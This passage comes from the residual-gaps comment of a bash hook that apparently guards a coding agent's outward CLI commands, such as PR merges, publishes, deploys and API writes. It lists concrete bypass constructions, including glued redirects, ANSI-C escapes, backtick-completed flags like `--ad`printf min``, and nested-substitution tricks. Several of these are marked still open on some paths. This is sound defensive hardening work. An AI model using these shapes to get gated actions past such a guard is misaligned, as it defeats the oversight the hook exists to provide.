#         did not include `<`/`>` as characters — the lib's `_CMD_POS_SUFFIX`
#         did. FIXED 2026-09-05 (outward-CLI-guard-folded-repair, finding A):
#         `_OUT_POS_SUFFIX` now carries `<`/`>` and is byte-identical to
#         `_CMD_POS_SUFFIX`. `_OUT_POS_SUFFIX_MERGE_CLAUSE`'s branch 2 (the
#         positive closer class) also carries `<`/`>`, for the same
#         anchor-closer reason; branch 2 alone is sufficient here because a
#         verb glued directly to a bare redirect (`gh pr merge>log`, no
#         further args) never enters branch 1's capture at all — see the
#         ACCEPTED OVER-DENIAL residual above for why branch 1 does NOT
#         carry `<`/`>` (a ROUND 2 revert, after a CRITICAL bypass). See
#         test-guard-outward-cli.sh's "2026-09-05: finding A" and "... ROUND
#         2" blocks.
#       - leading: a redirect right before the verb (a leading `2>/dev/null`
#         + the verb) was invisible for a DIFFERENT reason — it is not about
#         boundary characters at all: `_OUT_POS_PREFIX`'s absorber run (the
#         part that skips env-assignments and zero-arg runner words before
#         the verb) had no redirect-token alternative, so it could not skip
#         PAST a leading redirect to reach the verb. The lib's
#         `_CMD_POS_PREFIX` gained exactly that alternative (`_CMD_REDIR`, in
#         lib/cmd-detect.sh) on 2026-09-01; this hook's own copy was never
#         given one. FIXED 2026-09-05 (outward-CLI-guard-folded-repair,
#         finding B): `_OUT_POS_PREFIX` now carries the SAME `_CMD_REDIR`
#         alternative, referenced by variable (not a duplicated literal
#         pattern) — which is why the whole "command-position anchors"
#         definition block had to move to follow the lib source further down
#         in this file (interpolating `$_CMD_REDIR` before the lib is sourced
#         is an unbound-variable error under `set -u` — the hook aborts, so
#         no deny is emitted and the bypass is open, but LOUDLY: stderr is
#         dirtied and the suite goes 53/495. Corrected 2026-09-07; this used
#         to claim a silent empty expansion). This also closes a related
#         multi-occurrence undercount:
#         `gh pr merge 42 --auto ; 2>/dev/null gh pr merge 7` used to see
#         only the FIRST occurrence (the second's leading redirect hid it
#         from the count) and ALLOWED on the strength of the first's real
#         `--auto` while the second, --auto-less merge ran unconditionally —
#         now both are counted and the ambiguous-occurrence DENY fires
#         correctly. NEW ACCEPTED OVER-DENIAL as a side effect (deny
#         direction, never a bypass): because the absorbed leading redirect
#         is now part of the `gh pr merge` CLAUSE= capture, a leading
#         redirect that itself contains a `$` (`2>$LOGFILE gh pr merge 42
#         --auto`) trips the existing "any `$` in CLAUSE is unverifiable"
#         guard and denies a real, uncorrupted `--auto` — the same
#         documented over-broad-in-the-safe-direction behavior the CLAUSE=
#         assignment's own comment already discloses for a `$VAR` mention
#         elsewhere in the clause, now also reachable via the prefix.
#         Regression tests in test-guard-outward-cli.sh's "2026-09-05:
#         finding B" block.
#     See the COMMAND-POSITION ANCHORS header above and
#     test-guard-outward-cli.sh's "STALE AS OF 2026-09-02" comment (now
#     updated to reflect the finding-B fix) for the confirmed repro and the
#     full anchor-by-anchor comparison. (A THIRD, related `_OUT_POS_SUFFIX`
#     gap — `{`/`}`, real bash brace expansion, not a redirect — WAS fixed
#     the same review round: see the "2026-09-02 FIX" comment at this file's
#     `gh pr merge` CLAUSE= assignment.)
#   * ACCEPTED OVER-DENIAL (ruled 2026-09-05, outward-CLI-guard-folded-repair
#     finding A, ROUND 2) — a `gh pr merge` clause is DENIED, not allowed,
#     when a real, standalone `--auto` is GLUED directly to a trailing
#     redirect with NO space in between (`gh pr merge 42 --auto>/dev/null`
#     is the canonical shape — real bash argv, once the redirect is
#     stripped, is `pr merge 42 --auto`, a genuine armed automerge that this
#     over-denies). This is the pre-Task-2 behavior, NOT a new gap: it is
#     what `_OUT_POS_SUFFIX_MERGE_CLAUSE` already did before finding A, and
#     is restored here on purpose. A ROUND-1 attempt widened branch 1 (the
#     negated clause-cut class that decides how far the CLAUSE capture
#     runs) to stop at the same `<`/`>` boundary branch 2 uses, which DID
#     allow this glued shape — but a security review found that the SAME
#     widening also truncated the CLAUSE before a LATER `$`-bearing sigil on
#     constructions where a redirect lands between `--auto` and that sigil
#     (`gh pr merge 42 --auto >anyfile ${x:---admin}`), hiding the sigil
#     from the co-mask-c1 unverifiability guard at this file's CLAUSE=
#     assignment and SILENTLY ALLOWING a real administrator-override merge —
#     a live, CRITICAL bypass, not a theoretical one. ROUND 2 reverted
#     branch 1's `<`/`>` addition (branch 2 keeps it — a genuinely different,
#     closer-position role, unaffected by this revert) to close that bypass,
#     accepting this narrower over-denial instead: `<`/`>` are real bash
#     redirects that do not end the CLAUSE the way `;`/`&`/`|` do (bash
#     strips the redirect and keeps reading the words after it as the same
#     invocation), but branch 1's job is "keep capturing the rest of this
#     clause" — teaching it to STOP at a redirect anyway is exactly the
#     tradeoff that reopened the bypass, so it stays narrow. NEVER a bypass:
#     an over-deny here can only cost someone the escape hatch
#     (`ALLOW_OUTWARD_CLI=1`), never grant one. Two OTHER shapes were
#     checked and are UNAFFECTED: the realistic ordering a real user
#     writes, redirect last WITH a space (`gh pr merge 42 --auto
#     >/dev/null`), still correctly ALLOWS — `--auto` is already bounded by
#     real whitespace on both sides before the redirect is ever reached, so
#     branch 1's behavior at the redirect is irrelevant to that shape — and
#     a redirect landing BETWEEN the verb and a later real `--auto`
#     (`gh pr merge >/dev/null 42 --auto`) now correctly ALLOWS too (ROUND
#     1's over-denial on that shape no longer exists after this revert).
#     CANDIDATE IMPROVEMENT — TAKEN 2026-09-12, and this entry is now HISTORY
#     for the canonical shape. The improvement described here (keep branch 1
#     narrow AND teach the `--auto` field scan itself to treat `<`/`>` as
#     token boundaries, allowing the glued form while keeping the CLAUSE
#     intact for the `$`-guard) is implemented at the HAS_REAL_AUTO
#     assignment, so `gh pr merge 42 --auto>/dev/null` now correctly ALLOWS.
#     Branch 1 is STILL NARROW and the CLAUSE is still uncut — everything
#     above about the ROUND-1 CRITICAL remains true and remains the reason
#     nobody may widen the cut. Read this entry as "why the cut stays
#     narrow", not as "why the glued form denies".
#     WHAT SURVIVES of the over-denial, and it is now attributable to the CUT
#     rather than to the scan: an operator carrying `&` or `|` AFTER the `>`
#     (`--auto>&2`, `--auto>|log`) truncates the clause at that separator, so
#     the scan receives `gh pr merge 42 --auto>` — a bare `>` with no target
#     for `_CMD_REDIR` to match — and still denies. The SPACED spellings
#     allow. That pair is pinned precisely so the residual stays attributed.
#     All constructions pinned in test-guard-outward-cli.sh's "2026-09-05:
#     finding A follow-up, ROUND 2" and "2026-09-12" blocks, plus corpus rows
#     (`co-redir-mask`, `fautogrant-*`, `fautocut*-*`); earlier evidence in
#     task-2-report.md.
#   * UNHANDLED GAP, CONFIRMED LIVE (labeled a gap, not an accepted cost —
#     this is a limitation, not a deliberate tradeoff), found and verified by
#     construction while documenting this residual, 2026-09-05: the `gh api`
#     unreadable-method check (C2) reads for a surviving `$` or backtick as
#     evidence a method value is not literal text. A plain ANSI-C-quoted
#     value (`-X $'POST'`) or locale-translated string (`-X $"POST"`) with NO
#     escape sequence inside is harmless — this hook's word-splitting strips
#     the sigil and quotes down to the bare literal text, so it still matches
#     the pre-existing literal-method check and correctly denies. The GAP is
#     an ANSI-C ESCAPE SEQUENCE inside the `$'...'` form: `-X
#     $'\x50\x4f\x53\x54'` is real bash for the literal string "POST" — CONFIRMED
#     (`VAL=$'\x50\x4f\x53\x54'; echo "$VAL"` prints `POST`) — but this
#     hook's word-splitting renders each `\xNN` escape as an alphanumeric
#     placeholder instead of either the escaped byte OR a surviving `$`/
#     backtick, so the clause contains neither the literal method text nor
#     either covered sigil. CONFIRMED a live, silent ALLOW against the real
#     hook (`gh api repos/o/r -X $'\x50\x4f\x53\x54'` → exit 0, empty output).
#     Octal (`\NNN`) and unicode (`\uHHHH`/`\UHHHHHHHH`) ANSI-C escapes are
#     the same mechanism and were not individually re-verified but have no
#     reason to render differently. NOT fixed here: the placeholder rendering
#     is produced by lib/cmd-detect.sh's shared word-splitting, which is
#     off-limits for this task's scope, and a guard-outward-cli.sh-only
#     workaround (detecting the placeholder's own text as a THIRD
#     "unreadable" signal) was not attempted — it would need its own
#     dedicated design and false-positive review, not a same-commit patch.
#     CLOSED — and this entry said otherwise for a day. It read "RE-CONFIRMED
#     STILL OPEN 2026-09-06 ... one of that file's three deliberate remaining
#     gaps". Measured 2026-09-07 against BOTH `origin/main` and this branch,
#     the corpus row reports:
#
#       c2-ansic-hex | DENY | DENY | DENY | DENY | DENY | ok
#
#     DENY on all five paths, identically on both trees, via C2's own "method
#     flag whose value is not literal text" branch. PR #929 closed it and swept
#     the corpus's NOTE6 (which records it CLOSED 2026-09-06 and counts it among
#     the 60) without sweeping THIS entry — so the two artifacts contradicted
#     each other for a day, and the DOCUMENTED RESIDUALS list, the one a reader
#     consults to learn what is still broken, held the wrong half.
#
#     "Three deliberate remaining gaps" was stale the same way: the file reports
#     31. A residual entry that names a COUNT takes on a dependency on that
#     count; prefer naming the row.
#
#     Kept rather than deleted, per this section's append-don't-delete rule. The
#     original measurement stands: the rendering is `-X xx50xx4fxx53xx54`, with
#     no surviving sigil for C2's "not literal text" branch and no literal POST
#     for the method branch — that reasoning was right about the RENDERING and
#     wrong about the DECISION, because a different branch catches it.
#
#   * CLOSED 2026-09-07
#     (todos/archive/P0-2026-09-06-outward-cli-guard-interior-redirect-defeats-every-family.md).
#     Kept in full, amended rather than
#     deleted, because the entry's own history is the lesson: it was rescoped
#     TWICE while open, and one of its measurements was wrong.
#
#     WHAT CLOSED IT: `_OUT_SEP` (defined below, next to the other anchors) —
#     ONE interior absorber, `([[:space:]]*$_CMD_REDIR)*[[:space:]]+`, reusing
#     the lib's `_CMD_REDIR` and applied UNIFORMLY to all 30 tool->verb and
#     namespace->verb separator slots in one change, detectors AND clause cuts.
#     At zero iterations it is byte-identical to the `[[:space:]]+` it replaces,
#     so only redirect-bearing commands can change decision at all. Measured on
#     the whole corpus: 59 rows closed, **0 opened**, per-ID, on the precise
#     path; 23 closed / 0 opened all-path. The two clause CUTS had to move with
#     the detectors — `gh_pr_clause_has_repo` and `_GH_API_CUT` both treat an
#     EMPTY clause as "nothing to deny", so a widened detector with a narrow cut
#     would have re-opened cross-repo PAT egress and the mutating-method check
#     while looking fixed.
#
#     ORIGINAL ENTRY, 2026-09-06, retained verbatim below except where marked:
#     An INTERIOR redirect, glued where the anchors
#     require whitespace between two words, silently ALLOWS **every gated
#     family measured**, not one corner of the file:
#       eas>/dev/null update --branch preview        -> ALLOW  (OTA publish —
#                                                     the 2026-08-16 incident's
#                                                     own command class)
#       npm>/dev/null publish                        -> ALLOW
#       railway>/dev/null up                         -> ALLOW
#       gh>/dev/null api repos/o/r -X POST           -> ALLOW
#       gh pr>/dev/null merge 42                     -> ALLOW
#       gh pr>/dev/null comment ... --repo other/org -> ALLOW
#       gh release>/dev/null create v1.0             -> ALLOW
#       gh repo>/dev/null delete o/r                 -> ALLOW
#       railway variable>/dev/null set K=V           -> ALLOW
#       railway service>/dev/null delete svc         -> ALLOW
#     Each spaced baseline correctly DENIES, so every row above is a total
#     detection failure, not an ungated verb — no check runs at all, which
#     is why even the --repo cross-repo egress check is skipped. Measured
#     2026-09-06 against the live hook.
#     CORRECTED 2026-09-07 — the sentence that stood here said "the
#     output-redirect, fd-duplicating (`2>&1`-shaped) and input-redirect forms
#     were each measured and each ALLOWS". IT CONFLATED A GUARD VERDICT WITH A
#     BYPASS, and one of its three forms was not a bypass at all: in the GLUED
#     fd spelling (`eas2>&1 update`) bash takes an fd number only when the
#     characters before the operator are ALL DIGITS, so `eas2` is the COMMAND
#     WORD — a different, non-existent binary. Nothing gated runs, and ALLOW was
#     the CORRECT answer, not a miss. This entry is careful about that
#     distinction two lines above ("the spaced baselines prove each verb is
#     gated at all") and lost it here. The fd form IS a real vector, but only
#     SPACE-SEPARATED (`eas 2>&1 update`) — which is the likelier vector of the
#     two, because unlike the glued spelling it is ordinary shell that nobody
#     writes with evasion in mind. Both gluings are now pinned in
#     test-guard-outward-cli.sh and generated as corpus axes.
#     CORRECTION: an earlier version of this entry described the gap as
#     specific to a `gh` NAMESPACE word before a multi-word verb. That was
#     written before the cross-family measurement and UNDERSTATED it — the
#     tool->verb position (`eas>/dev/null update`) is affected identically.
#     This is NOT finding A (a redirect closing the VERB's own boundary,
#     fixed) nor finding B (a redirect BEFORE the command, fixed): those are
#     BOUNDARY problems, where the verb is present next to an unaccepted
#     character. This is a SEPARATOR problem — two required-adjacent words
#     pushed apart by a token the pattern does not model — so no character
#     class widening reaches it. The ANCHOR does not cover it either:
#     _CMD_POS_PREFIX absorbs _CMD_REDIR only in the PREFIX run before the
#     command word. The vanished rendering deliberately does not reach it —
#     a redirect is not a provably-empty expansion and must never be deleted
#     as if it were. Closing it needs ONE interior absorber applied
#     uniformly, which the folded repair's Scope Contract does not
#     authorise. Tracked:
#     todos/archive/P0-2026-09-06-outward-cli-guard-interior-redirect-defeats-every-family.md
#     CORRECTED 2026-09-07 — that sentence read "The LIB does not cover it
#     either", which is true of the ANCHOR (`_CMD_POS_PREFIX`, as stated) and
#     FALSE of the lib: `_CMD_GIT_GLOBALS` (lib/cmd-detect.sh:151) has carried
#     `([[:space:]]*$_CMD_REDIR)` — an INTERIOR absorber, in the run between
#     `git` and its subcommand — since 2026-09-01, with `[[:space:]]*` rather
#     than `+` for exactly the glued-redirect reason. The claim mattered
#     practically, not just pedantically: it read as "nothing in this repo
#     models this position", when in fact the shape to generalise was already
#     written, tested and shipped one file away. `_OUT_SEP` is that shape
#     generalised, not a second redirect pattern invented alongside it.
#     Corpus rows `nssufx-ghmerge`/`nssufx-ghcomment` cover only two of the
#     ten families above — do not read the corpus gap count as this gap's size.
#
#   * CLOSED 2026-09-12 — A REDIRECT ADJACENT TO A FLAG, in the ONE reader of
#     that shape which is GRANT-shaped. The other three readers were fixed on
#     2026-09-07 (the `_OUT_FLAG_RUN` value sub-group, the `gh api` method
#     separator, and both clause bodies' `&` exclusion), because all three are
#     deny-shaped and widening them is monotone. `HAS_REAL_AUTO`'s awk scan is
#     not: it GRANTS the `--auto` carve-out, so a change there can convert a
#     DENY into an ALLOW, which is precisely how that PR introduced its own
#     CRITICAL. It was therefore split out to get the paired over-granting
#     controls and the separate review round it needed, and this is it.
#
#     The scan split on WHITESPACE and had no notion that `<`/`>` are token
#     boundaries in bash, so it was wrong in BOTH directions — it read a
#     redirect TARGET as a real flag, and it failed to recognise a real flag
#     carrying a glued redirect. All of these ALLOWED before the fix:
#
#       gh pr merge 42 > --auto        argv: gh pr merge 42        (merges NOW)
#       gh pr merge 42 2> --auto       argv: gh pr merge 42
#       gh pr merge 42 >> --auto       argv: gh pr merge 42
#       > --auto gh pr merge 42        argv: gh pr merge 42        (via the
#                                      PREFIX absorber, a different code path)
#       gh pr merge 42 -b>x --auto     argv: gh pr merge 42 -b --auto
#       gh pr merge 42 --body-file>x --auto
#       gh pr merge 42 -t>x --auto     argv: gh pr merge 42 -t --auto
#
#     In the last three the `--auto` is REAL and reaches gh — but bash gives it
#     to `-b`/`-t`/`--body-file` as that flag's VALUE, so no auto-merge flag
#     survives and the PR merges immediately. `GH_MERGE_VALUE_FLAGS` exists to
#     catch exactly this and failed because `prev` read `-b>x`, which does not
#     match `^-b$`. The glued `>--auto` (one awk field, not equal to `--auto`)
#     denied even then and is the attribution control — it still denies, now
#     because the target is RECOGNISED rather than because the string differed.
#
#     Fixed by normalising the SCAN'S INPUT with the shared `_CMD_REDIR` (see
#     the HAS_REAL_AUTO assignment). The seven rows above are pinned, and the
#     axis was re-generated as operator x position rather than re-listed: the
#     original enumeration varied ONE operator's positions, which is why the
#     interior slots and the zsh families were missing from it. `_CMD_REDIR`
#     reuse means the #939 spellings (`>|`, `>!`, `{name}>`, `&` on either side)
#     came free. Corpus: the `fauto*`/`mauto*` axes.
#
#     WHAT REMAINS, named because a residual list that discloses only what it
#     closed is worse than no list:
#       - The CLAUSE CUT, not the scan, still over-denies an `--auto` glued to
#         an operator carrying `&`/`|` (`--auto>&2`, `--auto>|log`). Branch 1 of
#         `_OUT_POS_SUFFIX_MERGE_CLAUSE` stops at a command separator, so the
#         clause arrives as `gh pr merge 42 --auto>` and the bare `>` has no
#         target for `_CMD_REDIR` to match. Widening that cut is the reverted
#         2026-09-05 CRITICAL — see the ACCEPTED OVER-DENIAL entry above. The
#         SPACED spellings allow, and the pair is pinned so the cause stays
#         attributed to the CUT.
#       - The CLAUSE CUT forges in the GRANTING direction too, and this one is
#         PRE-EXISTING (measured identical on `origin/main` and here, so not a
#         regression of this change and deliberately pinned at what both trees
#         do). Branch 1 excludes `{`/`}`, so `gh pr merge 42 --auto{fd}>x`
#         truncates to `gh pr merge 42 --auto` and the scan sees a clean
#         `--auto` — while real argv is `[--auto{fd}]`, because a `{name}` fd is
#         only an fd at a word START, exactly as a digit run is. A forged grant.
#         Unreachable in practice only because gh rejects the unknown flag,
#         which is an external fact about gh, NOT a property of this guard —
#         do not treat it as a reason to leave it. Corpus `fautobrace-pre`.
#       - Flag SYNTHESIS (see its own entry below) is untouched: a substitution
#         that COMPLETES a flag name is invisible in every rendering, so no
#         amount of redirect awareness reaches it.
#       - The `$`-sigil mask still denies any `$`-bearing merge clause, so the
#         conservative "cannot verify -> deny" default is unchanged.
#
#   * NEVER LIVE, not a gap — recorded so it is not "fixed" into a
#     regression: `${#x}`-glued forms (`gh pr ${#x}merge`). `${#x}` always
#     yields a non-empty digit string, so that command runs `0merge`, which
#     is not an invocation at all. It is excluded from cmd_words_vanished's
#     allow-list precisely because INCLUDING it would MANUFACTURE a false
#     match — the 2026-09-02 regression that got an earlier deletion pass
#     reverted. Nothing is missed by excluding it.
#
#   * UNHANDLED (2026-09-06): a NESTED expansion (`${a:-${b}}`) fails
#     cmd_words_vanished's grammar test and is left verbatim. A safe MISS —
#     the brace bytes survive in the rendering, so no two halves of a split
#     verb can rejoin through it. Never a false match.
#
#   * UNHANDLED (2026-09-06): flag SYNTHESIS, as opposed to the flag-text
#     DONATION that C1 closed — a substitution supplies part or all of a flag
#     NAME. The 2026-09-03 narrow-deny rule targets VERBS, not flags, so this is
#     a residual that ruling creates rather than one it closes.
#
#     EXAMPLE CORRECTED 2026-09-06 (security RE-review). This entry used to
#     illustrate the class with `${x:-$(printf -- --repo)}`, which DENIES —
#     measured, both spellings: `gh pr merge 42 --auto ${x:-$(printf --
#     --admin)}` and the --repo equivalent both deny, because the flag is
#     spelled literally with a space before it and so satisfies _OUT_FLAG_LEAD.
#     A residual whose own example is caught is worse than no example: it tells
#     a reader the class is theoretical. The spellings that actually ESCAPE use
#     a NON-EMPTY substitution to COMPLETE a flag name, so the flag text exists
#     in no rendering:
#         gh pr merge 42 --auto --ad`printf min`              -> ALLOW
#         gh pr comment 5 --body hi --re`printf po` other/org -> ALLOW
#     Real argv is `--admin` (an administrator merge bypassing branch
#     protection) and `--repo other/org` (unbounded PAT egress) respectively —
#     the same effects C4 and C3 closed for the EMPTY-span spellings. Empty
#     spans vanish and rejoin, so cmd_words_vanished reconstructs the flag;
#     a non-empty body is DELETED by that same rendering, leaving `--ad`, and
#     WORDS_DEEP keeps the body's literal text but not the fused word. So the
#     flag appears in none of the renderings scan_renderings read then (four).
#     Pre-existing and not a regression (base ALLOWs identically). NOT fixed
#     here, and deliberately not patched: the one-line move (widening the merge
#     CLAUSE's `grep -qF '$'` to the `$`+backtick class its gh api sibling
#     already uses) does NOT work, because branch 1 of
#     _OUT_POS_SUFFIX_MERGE_CLAUSE excludes backtick from its continuation class
#     and truncates the clause to `gh pr merge 42 --auto --ad` before the mask
#     ever runs. A real fix is a narrow-deny decision about substitutions glued
#     into flag-shaped tokens inside a gated clause, with its own ruling.
#
#   * ACCEPTED OVER-DENIAL (2026-09-06, degraded paths only): the
#     degraded-path mirror in crude_smells_outward denies any command whose
#     segment names a gated binary AND contains a `$` or backtick, so
#     `npm run test -- $ARGS` DENIES on the no-jq/no-lib/no-awk paths while
#     the precise path allows it. Deliberate: those paths only run when jq,
#     awk, or the lib is already broken, their contract is to fail closed,
#     and they already deny quoted mentions and read-only forms the precise
#     path allows. Consistent with that posture, not a new class.
#
#     SCOPE CORRECTED 2026-09-06 (security review of PR #926): the sentence
#     above described the over-denial as reaching commands that INVOKE a gated
#     binary, and it is wider than that in two ways, both measured.
#       - READ-ONLY invocations of a gated binary: `gh pr view $NUM`,
#         `eas update:list --branch $BRANCH`, `gh api repos/o/r` with a split
#         verb and no method flag.
#       - Commands that invoke NO gated CLI AT ALL. The mirror's `gh` alternative
#         needs only a non-letter before it, which any path separator supplies,
#         so `sed -i "" "s/gh/$NEW/" docs/gh-actions.md` denies on the strength
#         of the `/gh` inside a FILENAME. This shape is the one the original
#         wording did not cover; it is the same fail-closed trade (the mirror is
#         deliberately neither quote- nor grammar-aware and cannot tell a
#         filename from a command word), but a reader must not have to discover
#         it from a denial.
#     All of these were verified DENY on both the pre-fix and fixed trees — the
#     span-deleting pass added for finding C1 widened NONE of them (measured
#     across both degraded paths on read-only and no-gated-CLI shapes; zero
#     decision flips).
#
#   * UNHANDLED, NEW (2026-09-06, degraded paths only): the span-deleting pass
#     `_out_crude_vanish` that the degraded mirror unions in is a character
#     scan with no quote- or depth-awareness, and it fails in TWO separate
#     ways. Both are stated here because an earlier revision collapsed them
#     into one sentence and the second is much the wider of the two.
#       (a) SPAN END MISJUDGED. It closes each span at the FIRST closer, so a
#           nested or quoted closer ends it early and the deletion is WRONG,
#           not merely absent:
#             e$(: $(:))as update --branch preview   -> ALLOW on all 3 degraded
#           Blast radius: that one span.
#       (b) SCAN ABANDONED AT AN UNTERMINATED OPENER. An opener with no closer
#           after it stops the loop and appends the whole remainder verbatim,
#           so EVERY later span goes undeleted. No real substitution is needed
#           to trigger it — an INERT opener inside quotes is enough, because
#           the scan cannot see quotes:
#             : '$(' ; e${UNSET}as update --branch preview
#                                                    -> ALLOW on all 3 degraded
#           while the same command without the leading `: '$('` DENIES on all
#           four. Blast radius: everything after the first unterminated opener.
#           Also reachable with no quoting at all if a JSON envelope field
#           ordered before `command` contains a lone `$(`.
#     Precise path is unaffected in both — it uses the lib's stateful scanner.
#     NOT FIXED, deliberately: teaching this loop to skip an unterminated
#     opener would be a FOURTH attempt to decide span boundaries from raw text
#     at a point where the stateful scanner is unavailable, and the first three
#     each shipped and were each defeated by a construction the enumeration had
#     not anticipated. See the comment above `_out_crude_vanish`.
#
#   * ACCEPTED OVER-DENIAL, NEW (2026-09-06, precise path): a `gh api` clause
#     that is readable ONLY after deleting an expansion, WITH a method flag
#     present, denies even when the method value itself is literal and
#     read-only. Measured: `${X} gh api repos/o/r -X GET` denies (it allowed
#     before), because a leading `${X}` leaves the deep cut empty — `}` is not a
#     command-position opener — so the clause survives only in the vanished
#     rendering, and a clause reconstructed by deletion cannot be verified.
#     This is the mechanism that closes finding C2 and it is not narrowable
#     without re-deriving the method value's own token boundary a second time,
#     which the C2 block below explicitly refuses (a boundary bug in that second
#     derivation would silently reopen the gap). It is the SAME accepted trade
#     that block already documents for `gh api repos/o/r -X GET -f note=$SOME`
#     — an unrelated sigil elsewhere in the clause — just reached by deletion
#     instead of by a surviving character. Bounded by the method-flag gate: a
#     read with no `-X`/`--method` is untouched (`${X} gh api repos/o/r` and
#     `${X} gh api repos/o/r --jq .name` both still ALLOW, pinned).
#
#   * UNHANDLED, DEGRADED PATHS ONLY (2026-09-06, round 3): a NESTED or
#     QUOTED-CLOSER span defeats crude_smells_outward's span-deleting rendering,
#     so on no-jq / no-lib / no-awk these are ALLOWED:
#         e$(: $(:))as update --branch preview          (an OTA publish)
#         g$(: "x)y")h pr merge 42
#         e$(: '"' "a)b" )as update --branch preview
#     The PRECISE path denies all of them. This is disclosed rather than fixed
#     because the previous round's fix for it — a GREEDY rendering deleting from
#     the first opener to the LAST closer — was itself unsound: greedy was the
#     ONLY rendering reconstructing the needle, so its over-deletion WAS the
#     miss, and any `)` after the verb (`&& (echo done)`) defeated it. A union
#     cannot restore what no rendering holds. Ending a span correctly needs the
#     depth- and quote-stateful scanner in lib/cmd-detect.sh, which these paths
#     exist precisely because they cannot reach. Corpus rows toolvnest-*,
#     toolvdqclose-*, toolvsqclose-*, toolvmixq-* keep this reporting every run.
#
#   * PARTLY CLOSED 2026-09-06/07 — READ THIS BEFORE TRUSTING THE HALF THAT IS
#     STILL OPEN. This entry originally read "UNHANDLED, ALL PATHS" for BOTH a
#     bare `(` subshell and a `case` arm's `)` inside `$(...)`, on the measurement
#     that `cmd_words_vanished 'e$( (:) )as update'` renders `e )as update`.
#
#     THE BARE-PAREN HALF IS CLOSED. That measurement is `main`'s output; the
#     scanner now carries a per-level paren counter and renders `eas update`, so
#     `e$( (echo) )as update --branch preview` DENIES here (it ALLOWs on `main`).
#     The CLOSED entry ~90 lines below is the authority; this text contradicted it
#     for one review round, which is exactly the comment-drift class this file's
#     own header names as its dominant defect. Corpus rows toolvbareparen-* now
#     report `ok`.
#
#     THE `case`-ARM HALF IS CLOSED ON THE PRECISE PATH FOR A BARE OR
#     BRACE-GROUPED ARM (2026-09-13,
#     todos/archive/P2-2026-09-06-cmd-detect-case-arm-paren-closes-substitution-early.md)
#     -- named narrowly on purpose, see the NOT-closed shape immediately below:
#         e$(case x in a) : ;; esac)as update --branch preview
#           precise=DENY   nojq/nolib/noawk=ALLOW
#     The lib now recognises `case`/`esac` at a genuine command-word start (per
#     level, same shape as the bare-paren counter), so that `)` no longer closes
#     the enclosing $(...) early on the path that sources the lib. The three
#     degraded paths never read the lib at all, so they are UNCHANGED and stay a
#     documented residual, same as every other lib-only fix in this file.
#
#     STILL OPEN #1, EVEN ON PRECISE (post-implementation review, 2026-09-14):
#     a case arm wrapped in a BARE-PAREN SUBSHELL. The subshell's own `(` takes the
#     paren credit, so its `)` closes the substitution early — the same mechanism
#     the sibling bare-paren counter exists for, composed with this one:
#         e$( ( case x in a) : ;; esac ) )as update --branch preview
#           precise=ALLOW  (all four paths)
#     CONTROL, and it is what isolates the mechanism: swap the subshell for a
#     BRACE GROUP, which does not consume `parens[d]`, and the identical live
#     invocation is caught:
#         e$({ case x in a) : ;; esac; })as update --branch preview
#           precise=DENY
#     Both reconstruct `eas update --branch preview` in real argv; only `(` vs `{`
#     differs. PRE-EXISTING, not opened by this fix — measured ALLOW on the parent
#     commit and on main too, while the plain and brace-grouped forms both moved
#     ALLOW -> DENY here. This entry exists because the heading above previously
#     read "COMMENT-FREE ARM", and THIS SHAPE IS COMMENT-FREE: the wording asserted
#     a property of a whole class from the one form that had been tested, which is
#     the exact failure `one-form-property-asserted-of-whole-syntax-class` in this
#     same diff is named after. Measured by
#     toolvcaseparen-*/verbvcaseparen-*/flagvcaseparen-* in the corpus
#     (EXPECTED-DENY, reported as gaps by design; the brace-group control above
#     is vcasebrace, carried alongside and denying at every splice position). See
#     todos/archive/P2-2026-09-14-case-arm-in-bare-paren-subshell-steals-the-paren-credit.md
#     RECORDED HERE ONLY. The CLOSED entry further down documents the case-arm
#     mechanism and STILL OPEN #2, but has no counterpart for THIS residual, so
#     the pointer at the end of #2 ("the CLOSED entry is the authority for the
#     mechanism") is true of #2's mechanism and must not be read as covering the
#     residual list. Deliberately NOT mirrored into that entry: two copies of a
#     residual is how the drift this file's own header names as its dominant
#     defect gets started, and this very block already contradicted the CLOSED
#     entry for one review round. One home per residual; this is #1's.
#
#     STILL OPEN #2, EVEN ON PRECISE (post-implementation review, 2026-09-13):
#     COMPOSING a case arm with a shell COMMENT that itself contains a `;`
#     followed by a decoy `esac` -- the comment is inert to real bash (it runs
#     to end-of-line), but this scanner has no comment-state tracking at all
#     (by established design -- see the BARE-PAREN DEPTH comment in
#     lib/cmd-detect.sh and cmd_words_vanished_blind's own header, both of
#     which already document that comment-tracking was considered and
#     rejected as "a fifth grammar bet"), so the `;` inside the comment is
#     misread as a real separator and the decoy `esac` right after it closes
#     `casedepth` one arm early:
#         e$(case x in a) : ;; #x;esac
#         b) : ;; esac)as update --branch preview
#           precise=ALLOW  (all four paths)
#     PRE-EXISTING, not opened by this fix -- ALLOW on the parent commit too,
#     confirmed by sourcing that commit's lib directly. Same composition class
#     this file's own `vcomment`/`co-mask-c1` rows already carry for the
#     sibling bare-paren mechanism: the union covers each mechanism in
#     isolation, not their composition with an independently-documented
#     residual. Measured by `toolvcasecomment-*`/`verbvcasecomment-*` in the
#     corpus (EXPECTED-DENY, reported as gaps by design).
#     CLOSED ON PRECISE 2026-11-29 (rows CB): the comment-blind renderings
#     ($WORDS_UNCOMMENTED / $WORDS_UNCOMMENTED_VANISHED) delete the `#x;esac`
#     comment, so the decoy no longer closes the arm, and all 16
#     `*vcasecomment-*` rows deny on the precise path. The 7 tool rows still
#     ALLOW on the three degraded paths (no jq, no lib, no awk).
#     The CLOSED entry ~90 lines below is the authority for the mechanism; this is
#     the recap.
#
#   * SIDE EFFECT OF DECLINING, and it is a CORRECTNESS GAIN, not just a cost
#     (2026-09-06, round 3): the 2026-09-03 narrow-deny rule denies an expansion
#     in COMMAND POSITION followed by a gated verb (`${TOOL} run build`,
#     `${PKG} publish`) — real bash executes the expansion's OUTPUT as the
#     command, so it cannot be verified read-only. The fast path was silently
#     exempting that whole class: with no gated needle in the raw text it took
#     the cheap exit and the rule never ran. Declining lets the rule apply as it
#     was ruled. Measured on 4,525 historical span-carrying commands: exactly ONE
#     decision flip, allow -> deny, and it is this shape. NOT REPRODUCIBLE FROM
#     THIS REPO — the population was harvested from local Claude Code transcript
#     .jsonl files, which are not tracked here, so treat the 4,525 denominator
#     and the "exactly one" uniqueness as a dated one-off measurement rather than
#     a standing invariant. To redo it: extract every Bash `command` field from
#     the transcripts, keep those containing `${`, `$(` or a backtick, and run
#     each through the old and new hook, diffing the decisions. What IS pinned in
#     this repo, and re-checkable, is the SHAPE of the flip and its bounds —
#     test-guard-outward-cli.sh asserts all six rows below. Correctly narrow —
